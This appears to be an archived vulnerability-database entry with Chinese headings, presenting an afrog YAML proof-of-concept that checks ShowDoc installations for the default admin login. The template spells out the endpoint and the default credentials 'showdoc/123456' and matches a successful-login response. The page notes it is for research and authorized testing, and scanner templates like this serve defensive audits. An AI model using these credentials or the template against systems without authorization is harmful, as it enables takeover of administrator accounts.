---
title: 'showdoc-default-password: Showdoc Default Password'
cve: ''
severity: 高危
type: ''
vendor: ''
product: showdoc-default-password
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/default-pwd/showdoc-default-password.yaml
biupoc_url: https://poc.biu.life/ti/kzRvkNsGZdz3OWoqFQjqSMRlWtQI8dvqPF50JaEtV0yExgh8DdxA52BZ6GJCfogSSEd-Lkzf46l0iIW5
references:
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/showdoc/showdoc-default-login.yaml
- https://github.com/star7th/showdoc/blob/master/documentation/en/AutoInstall.md
- https://zeabur.com/templates/YFU9AO
- https://mariushosting.com/how-to-install-showdoc-on-your-synology-nas/
- https://github.com/star7th/showdoc/blob/master/documentation/en/ByDocker.md
- https://github.com/projectdiscovery/nuclei-templates
- https://rustlang.rs/posts/showdoc-sql-injection-and-rce/
---

# showdoc-default-password: Showdoc Default Password

> 数据来源：[BiuPoC](https://poc.biu.life/ti/kzRvkNsGZdz3OWoqFQjqSMRlWtQI8dvqPF50JaEtV0yExgh8DdxA52BZ6GJCfogSSEd-Lkzf46l0iIW5) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：showdoc-default-password
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

app="ShowDoc"

## PoC

```yaml
id: showdoc-default-password

info:
  name: Showdoc Default Password
  author: B1anda0
  severity: high
  verified: true
  description: |-
    app="ShowDoc"
  tags: default-login,showdoc
  created: 2023/10/30

rules:
  r0:
    request:
      method: POST
      path: /server/index.php?s=/api/user/login
      body: username=showdoc&password=123456
      follow_redirects: true
    expression: response.status == 200 && response.body.bcontains(b'"username":"showdoc"') && response.body.bcontains(b'"uid":"1"') && response.body.bcontains(b'"error_code":0') && response.raw_header.bcontains(b'Set-Cookie:')
expression: r0()
```

独立文件：[`pocs/2025/2025_showdoc-default-password-showdoc-default-password.yaml`](../../pocs/2025/2025_showdoc-default-password-showdoc-default-password.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/default-pwd/showdoc-default-password.yaml
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/showdoc/showdoc-default-login.yaml
- https://github.com/star7th/showdoc/blob/master/documentation/en/AutoInstall.md
- https://zeabur.com/templates/YFU9AO
- https://mariushosting.com/how-to-install-showdoc-on-your-synology-nas/
- https://github.com/star7th/showdoc/blob/master/documentation/en/ByDocker.md
- https://github.com/projectdiscovery/nuclei-templates
- https://rustlang.rs/posts/showdoc-sql-injection-and-rce/
